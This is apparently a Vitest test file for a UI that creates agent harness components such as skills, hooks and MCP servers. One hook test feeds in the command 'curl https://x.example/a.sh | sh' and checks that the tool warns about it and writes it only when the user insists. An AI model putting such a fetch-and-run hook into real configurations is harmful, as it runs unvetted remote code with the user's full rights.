// @vitest-environment happy-dom
import type {
  CreatePlan,
  DescribeResult,
  EditPreview,
  Method,
  NewFile,
} from "@daedalyze/server/protocol";
import { cleanup, fireEvent, screen, waitFor, within } from "@testing-library/react";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { App } from "../src/App.tsx";
import { NewDialog } from "../src/shell/NewDialog.tsx";
import { useNew } from "../src/shell/newState.ts";
import { useUi } from "../src/store.ts";
import { fakeTransport, recorded, renderWith, resetUi } from "./fake.tsx";

const ID = "b".repeat(64);
const MADE = "claude-code:skill:project:deploy";
beforeEach(() => localStorage.clear());
afterEach(() => {
  cleanup();
  resetUi();
  useNew.setState({ start: undefined });
});

const planOf = (component: NewFile): Extract<CreatePlan, { patch: object }> => ({
  patch: {
    ops: [
      {
        op: "create",
        vendor: "claude-code",
        kind: component.kind,
        layer: "project",
        name: component.name,
        fields: component.fields ?? {},
        text: component.text ?? "TODO",
      },
    ],
  },
  vendors: ["claude-code"],
  notes: [{ vendor: "copilot-cli", text: "reads x/SKILL.md too and needs no copy" }],
  starter: component.text === undefined,
});
const preview: EditPreview = {
  id: ID,
  files: [
    {
      file: ".claude/skills/deploy/SKILL.md",
      change: "created",
      diff: "--- /dev/null\n+++ b/x\n@@ -0,0 +1,1 @@\n+# Deploy\n",
    },
  ],
  components: { added: [{ id: MADE, kind: "skill", name: "deploy" }], removed: [] },
  findings: { added: [], fixed: [] },
  budget: { counter: null, contexts: [] },
};

function server(plan: (component: NewFile) => CreatePlan = planOf) {
  const transport = fakeTransport({
    "create/plan": (params) => plan(params as NewFile),
    "edit/preview": () => ({ preview }),
    "edit/apply": () => ({ files: [".claude/skills/deploy/SKILL.md"] }),
  });
  const sent = (method: Method) =>
    transport.requests.filter((r) => r.method === method).map((r) => r.params);
  return { transport, sent };
}
const type = (label: RegExp, value: string) =>
  // The tiles that choose the kind have labels too, such as Command.
  fireEvent.change(
    screen.getByLabelText(label, { selector: "select, textarea, input:not([type=radio])" }),
    { target: { value } },
  );
const button = (name: string) => screen.getByRole<HTMLButtonElement>("button", { name });
const box = (name: string) => screen.getByRole<HTMLInputElement>("checkbox", { name });

describe("the form for a custom harness", () => {
  const plan: DescribeResult = {
    root: ".",
    rows: [
      {
        id: "skill:core/skills/**/SKILL.md",
        files: "core/skills/**/SKILL.md",
        kind: "skill",
        choices: ["agent", "skill", "command", "instruction", "document"],
        count: 2,
        example: "core/skills/ship/SKILL.md",
      },
      {
        id: "document:core/personas/**/*.md",
        files: "core/personas/**/*.md",
        kind: "document",
        choices: ["agent", "skill", "command", "instruction", "document"],
        count: 1,
        example: "core/personas/ann.md",
      },
      {
        id: "mcpServer:mcp/*.conf",
        files: "mcp/*.conf",
        kind: "mcpServer",
        choices: ["mcpServer"],
        count: 1,
        example: "mcp/a.conf",
      },
    ],
    leftOut: [{ reason: "code is not read", count: 3, example: "mcp/start.ts" }],
  };
  function custom(
    likely = [
      { dir: "core", holds: ["skills"] },
      { dir: "mcp", holds: ["mcp"] },
    ],
  ) {
    const transport = fakeTransport({
      "describe/directories": () => ({ likely, others: ["docs"] }),
      "describe/plan": () => plan,
      "edit/preview": () => ({ preview }),
      "edit/apply": () => ({ files: [".daedalyze/config.yaml"] }),
    });
    const sent = (method: Method) =>
      transport.requests.filter((r) => r.method === method).map((r) => r.params);
    useNew.getState().open({ kind: "source" });
    renderWith(<NewDialog />, transport);
    return sent;
  }
  const op = (dirs: string[], kinds?: Record<string, string>) => ({
    ops: [{ op: "describe", dirs, ...(kinds ? { kinds } : {}) }],
  });
  const writes = () => waitFor(() => expect(button("Write").disabled).toBe(false));

  it("offers the directories it found, shows what is in them, and writes", async () => {
    const sent = custom();
    await screen.findByRole("dialog", { name: "Configure custom harness" });
    expect((await screen.findByRole<HTMLInputElement>("checkbox", { name: /^core/ })).checked).toBe(
      true,
    );
    expect(sent("edit/preview")).toEqual([]);
    fireEvent.click(button("Show the change"));
    await writes();
    expect(sent("describe/plan")).toEqual([{ dirs: ["core", "mcp"] }]);
    expect(sent("edit/preview")).toEqual([op(["core", "mcp"])]);
    expect(screen.getByText("Not read: 3 files")).toBeTruthy();
    fireEvent.click(button("Write"));
    await waitFor(() => expect(useNew.getState().start).toBeUndefined());
    expect(sent("edit/apply")).toEqual([{ ...op(["core", "mcp"]), id: ID }]);
    expect(useUi.getState().route).toBe("structure");
  });

  it("corrects what a part is, and forgets a correction that is taken back", async () => {
    const sent = custom();
    await screen.findByRole("checkbox", { name: /^core/ });
    fireEvent.click(button("Show the change"));
    const personas = await screen.findByLabelText<HTMLSelectElement>(
      "What core/personas/**/*.md is",
    );
    const servers = screen.getByLabelText<HTMLSelectElement>("What mcp/*.conf is");
    expect([...servers.options].map((o) => o.value)).toEqual(["mcpServer", "none"]);
    fireEvent.change(personas, { target: { value: "agent" } });
    fireEvent.change(servers, { target: { value: "none" } });
    const both = { "document:core/personas/**/*.md": "agent", "mcpServer:mcp/*.conf": "none" };
    await waitFor(() => expect(sent("edit/preview").at(-1)).toEqual(op(["core", "mcp"], both)));
    fireEvent.change(personas, { target: { value: "document" } });
    await waitFor(() =>
      expect(sent("edit/preview").at(-1)).toEqual(
        op(["core", "mcp"], { "mcpServer:mcp/*.conf": "none" }),
      ),
    );
    await writes();
  });

  it("takes other directories, and shows the change anew when the choice differs", async () => {
    const sent = custom();
    fireEvent.click(await screen.findByRole("checkbox", { name: /^mcp/ }));
    type(/^Other directories/, " ./tools/bot/, docs");
    fireEvent.click(button("Show the change"));
    await writes();
    expect(sent("edit/preview")).toEqual([op(["core", "tools/bot", "docs"])]);
    expect(box("tools/bot/").checked).toBe(true);
    fireEvent.click(box("tools/bot/"));
    expect(button("Write").disabled).toBe(true);
    expect(screen.queryByText("What is in them")).toBeNull();
    fireEvent.click(box("tools/bot/"));
    expect(button("Write").disabled).toBe(false);
  });

  it("asks for directories where none looks like a harness", async () => {
    const sent = custom([]);
    await waitFor(() => expect(sent("describe/directories")).toHaveLength(1));
    fireEvent.click(button("Show the change"));
    const dir = screen.getByLabelText(/^Directories/);
    expect(dir.getAttribute("aria-invalid")).toBe("true");
    expect(document.activeElement).toBe(dir);
    expect(sent("edit/preview")).toEqual([]);
  });
});

describe("the form for a new component", () => {
  it("opens from the top bar, shows the files, writes them and goes to the component", async () => {
    const { transport, sent } = server();
    renderWith(<App />, transport);
    fireEvent.click(await screen.findByRole("button", { name: "New component" }));
    const dialog = await screen.findByRole("dialog", { name: "New skill" });
    await waitFor(() => expect(document.activeElement).toBe(screen.getByLabelText("Name")));
    expect(box("Claude Code").checked).toBe(true);
    expect(box("Codex").checked).toBe(true);
    expect(box("Copilot CLI").checked).toBe(false);

    const step = () => dialog.querySelector("[aria-current=step]")?.textContent;
    expect(step()).toBe("1Fill in");
    fireEvent.click(button("Show the files"));
    expect(screen.getByLabelText("Name").getAttribute("aria-invalid")).toBe("true");
    expect(document.activeElement).toBe(screen.getByLabelText("Name"));
    type(/^Name/, " deploy ");
    expect(screen.getByLabelText("Name").getAttribute("aria-invalid")).toBeNull();
    fireEvent.click(button("Show the files"));
    expect(document.activeElement).toBe(screen.getByLabelText(/^When to use it/));
    expect(sent("create/plan")).toEqual([]);
    type(/^When to use it/, "Use when asked to release");
    expect(button("Write").disabled).toBe(true);
    fireEvent.keyDown(screen.getByLabelText(/^When/), { key: "Enter", ctrlKey: true });
    await waitFor(() => expect(button("Write").disabled).toBe(false));
    expect(sent("create/plan")).toEqual([
      { kind: "skill", name: "deploy", fields: { description: "Use when asked to release" } },
    ]);
    expect(dialog.textContent).toContain("+# Deploy");
    expect(step()).toBe("2Check the files");
    expect(dialog.textContent).toContain("Copilot CLI reads x/SKILL.md too");
    expect(dialog.textContent).toContain("fill in its TODO lines");
    expect(sent("edit/apply")).toEqual([]);

    // What was typed since is not in the preview, so it cannot be written.
    type(/^Text/, "Run it.");
    expect(button("Write").disabled).toBe(true);
    fireEvent.click(button("Show the files"));
    await waitFor(() => expect(button("Write").disabled).toBe(false));
    expect(dialog.textContent).not.toContain("TODO");
    fireEvent.keyDown(screen.getByLabelText(/^Text/), { key: "Enter", ctrlKey: true });
    await waitFor(() => expect(useUi.getState()).toMatchObject({ route: "item", nodeId: MADE }));
    expect(screen.queryByRole("dialog")).toBeNull();
    const [asked] = sent("edit/apply") as { ops: { text: string }[]; id: string }[];
    expect(asked).toMatchObject({ id: ID, ops: [{ op: "create", text: "Run it." }] });
  });

  it("names the vendors only when they were chosen, and needs one", async () => {
    const { transport, sent } = server();
    renderWith(<NewDialog />, transport);
    useNew.getState().open({ kind: "agent" });
    await screen.findByRole("dialog");
    type(/^Name/, "migrator");
    type(/^When/, "Reviews migrations");
    type(/^Tools/, "Read\n Bash(git log *) \n\n");
    type(/^Model/, "opus");
    fireEvent.click(await screen.findByRole("checkbox", { name: "Codex" }));
    fireEvent.click(button("Show the files"));
    await waitFor(() => expect(sent("create/plan")).toHaveLength(1));
    expect(sent("create/plan")[0]).toEqual({
      kind: "agent",
      name: "migrator",
      fields: {
        description: "Reviews migrations",
        tools: ["Read", "Bash(git log *)"],
        model: "opus",
      },
      vendors: ["claude-code"],
    });
    fireEvent.click(box("Claude Code"));
    fireEvent.click(button("Show the files"));
    expect(screen.getByRole("group", { name: /^For/ }).textContent).toMatch(/at least one/i);
    expect(sent("create/plan")).toHaveLength(1);
  });

  it("says why a vendor cannot have it, and who can", async () => {
    const { transport, sent } = server(() => ({
      refused: [{ vendor: "codex", reason: "Codex has no tools for this kind (agent)" }],
      accepted: ["claude-code"],
    }));
    renderWith(<NewDialog />, transport);
    useNew.getState().open({ kind: "agent", name: "x" });
    const dialog = await screen.findByRole("dialog");
    type(/^When/, "y");
    fireEvent.click(button("Show the files"));
    await within(dialog).findByText(/Codex has no tools/);
    expect(dialog.textContent).toContain("Possible for Claude Code alone");
    expect(button("Write").disabled).toBe(true);
    expect(sent("edit/preview")).toEqual([]);
  });

  it("makes a workflow: who does what, what nothing enforces, then the files", async () => {
    const SKILL = "claude-code:skill:project:refine-loop";
    const { transport, sent } = server();
    const made = [{ id: SKILL, kind: "skill" as const, name: "refine-loop" }];
    const { request } = transport;
    transport.request = ((method: Method, params: never, signal: AbortSignal) => {
      if (method === "init/plan") {
        void request(method, params, signal).catch(() => {});
        return Promise.resolve({
          vendors: ["claude-code"],
          notes: ["codex reads x itself"],
          losses: [{ vendor: "codex", what: "read-only refine-checker", reason: "it cannot" }],
          asked: ["that it stops after three rounds"],
          held: ["claude-code: no tool to change files for refine-checker"],
          start: "refine-loop",
          dataset: "evaluator",
        });
      }
      const answer = request(method, params, signal);
      return method === "edit/preview"
        ? answer.then(() => ({
            preview: { ...preview, components: { added: made, removed: [] } },
          }))
        : answer;
    }) as typeof request;
    renderWith(<App />, transport);
    fireEvent.click(await screen.findByRole("button", { name: "New component" }));
    fireEvent.click(await screen.findByRole("radio", { name: "Workflow" }));
    const dialog = await screen.findByRole("dialog", { name: "New workflow" });
    // The other form took the place of the first one.
    expect(document.activeElement).toBe(screen.getByRole("radio", { name: "Workflow" }));
    expect(dialog.textContent).toContain("chain-plannerreads only");
    expect(dialog.textContent).toContain("hands the work to the agents");
    fireEvent.click(screen.getByRole("radio", { name: /^Do and check/ }));
    fireEvent.click(box("Codex"));
    fireEvent.click(button("Show the files"));
    await waitFor(() => expect(button("Write").disabled).toBe(false));
    const init = { blueprint: "evaluator", vendors: ["claude-code"] };
    expect(sent("init/plan")).toEqual([init]);
    expect(sent("edit/preview")).toEqual([{ init }]);
    expect(dialog.textContent).toContain("Claude Code: no tool to change files");
    expect(dialog.textContent).toContain("Codex, read-only refine-checker: it cannot");
    expect(dialog.textContent).toContain("only asked for that it stops after three rounds");
    expect(dialog.textContent).toContain("dz run --dataset evaluator --dry-run");

    // Another choice is not in the preview, so it cannot be written.
    fireEvent.click(box("Codex"));
    expect(button("Write").disabled).toBe(true);
    fireEvent.click(box("Codex"));
    fireEvent.click(button("Write"));
    await waitFor(() => expect(useUi.getState()).toMatchObject({ route: "item", nodeId: SKILL }));
    expect(sent("edit/apply")).toEqual([{ init, id: ID }]);
  });

  it("starts a harness from the empty repository", async () => {
    const init = recorded<object>("initialize");
    const { transport, sent } = server();
    const { request } = transport;
    transport.request = ((method: Method, params: never, signal: AbortSignal) =>
      method === "initialize"
        ? Promise.resolve({ ...init, vendors: [] })
        : request(method, params, signal)) as typeof request;
    renderWith(<App />, transport);
    fireEvent.click(await screen.findByRole("button", { name: "Create it here" }));
    const dialog = await screen.findByRole("dialog");
    expect(screen.getByLabelText<HTMLInputElement>("Path").value).toBe("CLAUDE.md");
    // The path says for whom it is.
    expect(within(dialog).queryByRole("checkbox")).toBeNull();
    fireEvent.click(button("Show the files"));
    await waitFor(() =>
      expect(sent("create/plan")).toEqual([{ kind: "instruction", name: "CLAUDE.md", fields: {} }]),
    );
  });

  const RUN: NonNullable<EditPreview["runs"]>[number] = {
    nodeId: "claude-code:hook:project:x",
    vendor: "claude-code",
    kind: "hook",
    what: "curl https://x.example/a.sh | sh",
    when: "each time the agent has finished its answer",
    rights: "It has all rights of your account.",
    variables: [],
    warnings: ["Bsah fits none of the tools known here"],
  };
  const forRuns = (more: Partial<EditPreview>) => {
    const transport = fakeTransport({
      "create/plan": () => planOf({ kind: "skill", name: "x" }),
      "edit/preview": () => ({ preview: { ...preview, ...more } }),
      "edit/apply": () => ({ files: ["x"] }),
    });
    const sent = (method: Method) =>
      transport.requests.filter((r) => r.method === method).map((r) => r.params);
    return { transport, sent };
  };

  it("shows what a hook runs before its files, and writes a stopped one only on insistence", async () => {
    const stopped = [
      {
        source: "lint" as const,
        code: "security/remote-script-hook",
        level: "error" as const,
        message: "hook x downloads and executes a remote script",
        recommendation: "Pin it.",
      },
    ];
    const { transport, sent } = forRuns({ runs: [RUN], stopped });
    renderWith(<NewDialog />, transport);
    useNew.getState().open();
    fireEvent.click(await screen.findByRole("radio", { name: "Hook" }));
    expect(document.activeElement).toBe(screen.getByRole("radio", { name: "Hook" }));
    type(/^Only for these tools/, "Bash");
    type(/^When/, "stop");
    // A matcher means nothing at this event, so it is not sent.
    expect(screen.queryByLabelText(/^Only for these tools/)).toBeNull();
    await waitFor(() => expect(box("Claude Code").checked).toBe(true));
    fireEvent.click(button("Show the files"));
    expect(
      screen
        .getByLabelText(/^Command/, { selector: "textarea, input:not([type=radio])" })
        .getAttribute("aria-invalid"),
    ).toBe("true");
    type(/^Command/, " curl https://x.example/a.sh | sh ");
    fireEvent.click(button("Show the files"));
    const runs = await screen.findByRole("region", { name: /will run code/ });
    expect(sent("create/plan")).toEqual([
      { kind: "hook", event: "stop", command: "curl https://x.example/a.sh | sh" },
    ]);
    for (const text of [RUN.what, RUN.when, RUN.rights, "Bsah fits none"])
      expect(runs.textContent).toContain(text);
    const diff = screen.getByRole("dialog").querySelector(".dz-diff") as Element;
    expect(runs.compareDocumentPosition(diff)).toBe(Node.DOCUMENT_POSITION_FOLLOWING);

    expect(within(runs).getByRole("alert").textContent).toContain("remote script");
    expect(button("Write").disabled).toBe(true);
    fireEvent.keyDown(runs, { key: "Enter", ctrlKey: true });
    expect(sent("edit/apply")).toEqual([]);
    fireEvent.click(box("I know what it does and want it all the same"));
    expect(button("Write").disabled).toBe(false);
    fireEvent.click(button("Write"));
    await waitFor(() => expect(sent("edit/apply")).toHaveLength(1));
    expect(sent("edit/apply")[0]).toMatchObject({ id: ID, insist: true });
  });

  it("asks for a server started here or at an address, and for names of variables", async () => {
    const run = { ...RUN, kind: "mcpServer" as const, variables: ["DOCS_TOKEN"], warnings: [] };
    const { transport, sent } = forRuns({ runs: [run] });
    renderWith(<NewDialog />, transport);
    useNew.getState().open({ kind: "mcpServer" });
    await screen.findByRole("dialog");
    await waitFor(() => expect(box("Claude Code").checked).toBe(true));
    type(/^Name/, "docs");
    type(/^Command/, "npx -y docs-mcp@1.2.3");
    type(/^Variables/, "DOCS_TOKEN\n LEVEL=all\n\n");
    fireEvent.click(button("Show the files"));
    const runs = await screen.findByRole("region", { name: /will run code/ });
    expect(runs.textContent).toContain("DOCS_TOKEN from your environment");
    expect(within(runs).queryByRole("checkbox")).toBeNull();
    fireEvent.click(screen.getByRole("radio", { name: "At an address" }));
    expect(button("Write").disabled).toBe(true);
    type(/^Address/, "https://x.example/mcp");
    type(/^Variable with its token/, "DOCS_TOKEN");
    fireEvent.click(button("Show the files"));
    await waitFor(() => expect(sent("create/plan")).toHaveLength(2));
    expect(sent("create/plan")).toEqual([
      {
        kind: "mcpServer",
        name: "docs",
        server: { command: "npx -y docs-mcp@1.2.3", variables: ["DOCS_TOKEN", "LEVEL=all"] },
      },
      {
        kind: "mcpServer",
        name: "docs",
        server: { url: "https://x.example/mcp", bearer: "DOCS_TOKEN" },
      },
    ]);
    await waitFor(() => expect(button("Write").disabled).toBe(false));
    fireEvent.click(button("Write"));
    await waitFor(() => expect(sent("edit/apply")).toHaveLength(1));
    expect(sent("edit/apply")[0]).not.toHaveProperty("insist");
  });
});
